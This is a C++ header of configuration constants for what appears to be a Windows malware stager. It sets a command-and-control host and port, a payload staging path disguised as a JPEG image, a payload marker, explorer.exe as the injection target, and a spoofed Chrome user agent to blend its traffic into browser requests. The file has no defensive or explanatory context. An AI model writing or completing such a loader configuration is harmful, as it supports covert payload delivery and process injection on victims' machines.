#pragma once
#include <windows.h>
#include <winhttp.h>

static const wchar_t* C2_HOST     = L"192.168.0.104";
static const INTERNET_PORT C2_PORT = 8443;

static const bool C2_SECURE       = true;

static const wchar_t* STAGE_PATH   = L"/img/logo.jpg";

static const char* PAYLOAD_MARKER  = "<<PAYLOAD>>";

static const wchar_t* TARGET_PROCESS = L"explorer.exe";

static const wchar_t* USER_AGENT    = L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36";
